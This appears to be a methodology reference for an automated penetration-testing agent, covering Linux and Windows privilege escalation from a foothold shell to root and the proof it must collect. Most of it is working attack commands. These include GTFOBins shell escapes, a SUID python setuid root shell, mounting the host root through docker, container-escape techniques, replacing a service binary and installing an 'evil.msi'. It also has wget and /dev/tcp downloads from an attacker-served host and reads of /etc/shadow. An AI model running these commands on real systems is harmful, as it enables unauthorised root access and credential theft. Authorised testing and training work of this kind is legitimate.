# Privilege-Escalation Methodology — Reference

> Depth ≥150 lines; content migrated from research/privilege-escalation.md. Case layout + output contract per CR-04/CR-01/CR-02/CR-05.
> Input: foothold shell from exploitation. Output: root/Administrator access + proof.

## Case Folder Contract (CR-04)

```bash
CASE=$(date +%Y%m%d)-<slug>          # e.g. 20260802-e01
mkdir -p work/$CASE/{evidence,scans,findings,report}
# MANDATORY output locations (fixed, do not change):
#   findings.json   → work/$CASE/findings/findings.json
#   evidence files  → work/$CASE/evidence/
#   scan outputs    → work/$CASE/scans/
#   scope.md        → work/$CASE/scope.md with target: + auth: (status/basis/evidence_of_auth)
# When the run ends, also copy findings.json to the run root (benchmark archive).
```

No shell → this skill does not run (exploitation first). No root proof → finding is not accepted.

## Output Contract (CR-01/CR-02/CR-05)

- `findings.json` is a BARE JSON ARRAY at the root. Never wrap it: `{"findings": [...]}` → validator rejects (exit 1).
- Each finding is ONE object from `schemas/findings.schema.json`.
- `Unscored` → vector `""` (EMPTY) + baseScore `0.0`. Filled vector + Unscored = validator error.
- Scored → vector `"CVSS:4.0/..."` + baseScore + severity band.
- Scoring contract: (1) verified root/Administrator → score immediately; (2) candidates/unverified vectors → Unscored; (3) reporting skill scores the rest at merge; (4) validator rule: Unscored = empty vector + 0.0.
- Root claim without `id` proof (uid=0) → rejected report.
- MANDATORY: `python3 skills/reporting/scripts/validate_findings.py work/$CASE/findings/findings.json` → exit 0 or the task is NOT complete.

## Tool Selection (with Fallbacks)

| Tool | Use | When | Fallback |
|---|---|---|---|
| linpeas.sh | Full surface inventory (SUID, sudo, cron, caps, writable) | First inventory — output is huge, filter it | linEnum.sh |
| sudo -l (manual) | Instant sudo vector check | First 10 seconds | — |
| find SUID (manual) | Instant SUID vector check | First 10 seconds | `find / -perm -u+s -type f` |
| pspy | Catch invisible/time-based cron jobs | Cron suspicion — watch 60–120 s | manual `watch -n1 ps aux` |
| linux-exploit-suggester (les.sh) | Kernel exploit candidates | LAST, riskiest | manual `uname -a` + CVE research |
| winPEAS / PowerUp / Seatbelt | Windows equivalents | Windows foothold | `whoami /priv` + `accesschk` |
| docker/lxd check | Container escape | Group membership (`id \| grep docker`) | manual `ls -la /var/run/docker.sock` |

Order fixed by risk: sudo → SUID → cron/pspy → PATH → writable/systemd → capabilities → docker → kernel exploit (last + approval).

## Step-by-Step Commands

### Step 1 — First 10 Seconds (basic info)

```bash
id && whoami && hostname && uname -a && cat /etc/os-release
sudo -l 2>/dev/null
find / -perm -4000 -type f 2>/dev/null
ls -la /etc/crontab /etc/cron* /var/spool/cron 2>/dev/null
ip a && cat /etc/hosts && cat /etc/passwd | grep -v nologin
```

Expected output: user context, sudo entries, SUID binaries, cron files, network/users. Windows: `systeminfo` + `whoami /priv` first (Linux tools do not run there).

### Step 2 — Automatic Inventory (linpeas)

```bash
# Serve from your machine:
cd /tmp && python3 -m http.server 8000
# On target:
wget -q http://<IP>:8000/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh
./linpeas.sh > /tmp/linpeas.out 2>&1
# Filter — linpeas yields CANDIDATES, not findings:
grep -iE "possible|vulnerable|writable|interesting|CVE-" /tmp/linpeas.out | head -50
```

Expected output: `/tmp/linpeas.out` (copy to `work/$CASE/scans/`) + filtered candidate lines. Every candidate gets a manual verification command.

### Step 3 — Vector Verification (safe → risky)

```bash
# 3.1 SUDO — easiest win:
sudo -l    # "(ALL) NOPASSWD: /usr/bin/vim" → GTFOBins:
sudo vim -c ':!sh'
# 3.2 SUID:
find / -perm -4000 -type f 2>/dev/null
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'   # if python3 is SUID
# 3.3 Cron (root-run, writable script):
cat /etc/crontab && ls -la /etc/cron.d/
pspy64 -i 1 -c 2 2>/dev/null          # invisible crons; wait 60-120 s
# 3.4 PATH hijack — only when cron/script uses a relative path:
#   /etc/crontab: "*/5 * * * * root backup" → create /tmp/backup + prepend PATH
# 3.5 Writable files / systemd:
find / -writable -type f 2>/dev/null | grep -vE "^/(proc|sys|run)"
# 3.6 Capabilities:
getcap -r / 2>/dev/null               # cap_setuid+ep → setuid exploit
# 3.7 Docker/LXD:
id | grep -E "docker|lxd"
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

GTFOBins lookup — every sudo/SUID binary gets a match before any manual attempt:
`curl -s "https://gtfobins.github.io/gtfobins/<binary>/" | grep -iE "sudo|suid"`, or offline `grep -r "<binary>" /usr/share/gtfobins/`. Common escapes:

| Binary | Sudo/SUID escape |
|---|---|
| vim | `vim -c ':!sh'` |
| python3 | `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'` |
| find | `find . -exec sh -p \; -quit` |
| bash | `bash -p` (SUID bash) |
| less/more | `less /etc/passwd` then `!sh` (sudo) |
| awk | `awk 'BEGIN{system("/bin/sh")}'` |
| env | `env /bin/sh` |
| perl | `perl -e 'exec "/bin/sh";'` |
| socat | `socat stdin exec:/bin/sh` |
| git | `git -p help` then `!/bin/sh` (sudo) |

Rule: the working escape command is copied into `root-proof.txt` and the finding's `references` gets `GTFOBins: <binary>`.

Every sudo/SUID binary needs its GTFOBins match (gtfobins.github.io). SUID shells use `bash -p`, not plain `bash`.

### Step 4 — Kernel Exploit (LAST RESORT)

```bash
wget -q http://<IP>:8000/les.sh -O /tmp/les.sh && bash /tmp/les.sh | grep -iE "CVE-2[0-9]{3}" | head -10
uname -a
```

Crash risk (foothold loss, client outage). Lab/client approval required before running. Match `uname -a` against the exploit's supported kernel range.

### Step 5 — Proof and Normalize

```bash
id > work/$CASE/evidence/root-proof.txt
cat /etc/shadow | head -3 >> work/$CASE/evidence/root-proof.txt
sha256sum work/$CASE/evidence/root-proof.txt > work/$CASE/evidence/root-proof.txt.sha256
python3 skills/privilege-escalation/scripts/normalize_privilege_escalation.py /tmp/linpeas.out --target <HOST> > work/$CASE/findings/findings.json
python3 skills/reporting/scripts/validate_findings.py work/$CASE/findings/findings.json   # exit 0 required
```

Mandatory: `id` showing `uid=0`, `whoami`. Finding fields: vector (e.g. `sudo-nopasswd-vim`), technique (MITRE T1548.003), from → to, evidence, remediation.

## Container Escape (Step 2.5 depth)

Detection: `ls /.dockerenv`; `cat /proc/1/cgroup | grep -iE "docker|kubepods|lxc"`; `capsh --print` (root in container = many caps but NOT host root); hostname != `/etc/hostname`.

- docker.sock: `curl --unix-socket /var/run/docker.sock http://localhost/containers/json`; create a privileged container with `"Binds":["/:/host"]` and read `/host/etc/shadow`. Fallback when no image: `docker run` needs an image — check `docker images`; socket write access alone may allow pulling one.
- cgroup release_agent (privileged + cap_sys_admin): mount cgroup, `notify_on_release=1`, write release_agent path, trigger with a process in the cgroup. The release_agent runs on the HOST as root.
- nsenter: with `pid=host` namespace visible (`/proc/1` = host init), `nsenter --target 1 --mount --uts --ipc --net --pid -- sh` → host namespaces.
- k8s: service account token at `/var/run/secrets/kubernetes.io/serviceaccount/`; weak RBAC → `pods/create` with hostPath mount → host FS. Report token + RBAC exposure (CWE-284).
- Known kernel/container escapes (version-dependent, exploitation-skill bridge): CVE-2019-5736 (runC), CVE-2022-0492 (cgroup), CVE-2021-22555 (netfilter), CVE-2020-14386 (af_packet).

Reporting rule: container `uid=0` alone = candidate (`open`), Unscored. Confirmed container escape (host FS/PID-1 proof) = CWE-250/CWE-653, scored with the host-level impact.

## Windows Vectors (Step 2.6 depth)

- Inventory: `whoami /priv` (privileges), `whoami /groups`, `systeminfo`, `net user`, `sc query state= all` (services).
- winPEAS present → `winPEASx64.exe`; else PowerUp (`Invoke-AllChecks`) or manual set below.
- Unquoted service path: `wmic service get name,pathname | findstr /v "\""` → path with spaces + no quotes → drop a binary in the writable dir; restart via `sc start` (needs service start right) or wait for reboot.
- Weak service perms: `sc qc <svc>` → BINARY_PATH_NAME writable (`icacls <binary>`); replace with a payload exe; restart the service → SYSTEM.
- AlwaysInstallElevated: both HKLM+HKCU `...\Windows\Installer\AlwaysInstallElevated` = 1 → `msiexec /i evil.msi /quiet` → SYSTEM.
- Token impersonation: SeImpersonate/SeAssignPrimaryToken → JuicyPotato/PrintSpoofer/GodPotato (potato family); read-only environments → detect + report, no exploit write.
- UAC: `EnableLUA=0` (HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System) → admin token direct; `EnableLUA=1` → detect + report (bypass = separate approved exercise).

Proof: `whoami` = `NT AUTHORITY\SYSTEM` + protected file read, stamped into root-proof.txt (SKILL Step 4 pattern).

## Edge Cases

- **No linpeas transfer possible** (no wget/curl on target): `bash -c 'exec 3<>/dev/tcp/<IP>/8000'` fetch or paste via the shell; else manual checklist (sudo -l, find SUID, crontab) covers the same ground.
- **Outbound network blocked**: can't download tools — use only built-in commands (`sudo -l`, `find`, `getcap`, `cat /etc/crontab`); pspy skipped, rely on `watch -n1 ps aux`.
- **Kernel version mismatch**: les.sh lists CVEs but `uname -a` doesn't match the exploit's range — do NOT run; report "no viable kernel vector".
- **SUID bash drops euid**: plain `bash` on a SUID shell loses root — always `bash -p`.
- **PATH hijack on absolute-path cron**: script invoked with full path → PATH vector is dead; check `cat /etc/crontab` first, move to writable-file vector.
- **Windows target**: Linux tools absent — `systeminfo`, `whoami /priv`, `winPEAS`, `PowerUp` (unquoted paths, service permissions, DLL hijack), `SeImpersonate` → potato exploits with approval.
- **Docker group without images**: `docker run` needs an image — `docker images` first; if none, `--privileged` containers or socket write access instead; else skip to next vector.
- **Sudo requires password**: `sudo -l` shows a password requirement — try with known creds from the session, check `Defaults env_keep` for env injection, or skip to SUID; NOPASSWD is the find, not password-sudo.
- **No SUID, no sudo, no cron**: remaining surface is writable files, capabilities, docker, or kernel — run `getcap -r /`, `find / -writable`, `id | grep docker` before concluding; empty inventory means the host is hardened, not "done".
- **pspy killed too early**: cron fires on a minute boundary — watch 60–120 s minimum; restart pspy if the suspected job window passes.

- **Host reboots / shell drops mid-vector**: foothold is lost — re-establish via the exploitation skill, then re-run Step 1; vectors verified before the reboot stay valid only if the config changed.
- **Container escape instead of host root**: `id` shows containerized root — check `/proc/1/cgroup` and `capsh --print`; container root is NOT host root, report it as container escape with separate impact.

## Pitfalls

| Pitfall | Result | Avoidance |
|---|---|---|
| Kernel exploit first | System crash, foothold loss, client outage | Safe vectors first, kernel LAST |
| Whole linpeas dump as report | 1000+ lines of garbage | grep filter + manual verify |
| No GTFOBins check | "SUID found but no shell" | Match every sudo/SUID binary |
| PATH hijack without absolute-path check | Wasted vector | `cat /etc/crontab` first |
| Plain `bash` on SUID | euid drops, no root | `bash -p` |
| Linux tools on Windows | command not found, time wasted | OS detection first: `systeminfo` / `whoami /priv` |
| Killing pspy early | Cron escapes detection | Watch 60–120 s |
| No root proof | Report rejected | `id` (uid=0) to file — mandatory |

## References

- GTFOBins (gtfobins.github.io)
- MITRE ATT&CK TA0004: T1548 (abuse elevation control), T1068 (exploitation for privilege escalation)
- PayloadsAllTheThings privesc checklist, HackTricks privesc
- winPEAS/PowerUp/Seatbelt docs (Windows vectors)
- Research source: `research/privilege-escalation.md` (§1 tool comparison, §2 step-by-step, §4 pitfalls)
- MITRE ATT&CK matrix navigation: attack.mitre.org/tactics/TA0004 (vector → technique mapping for findings)
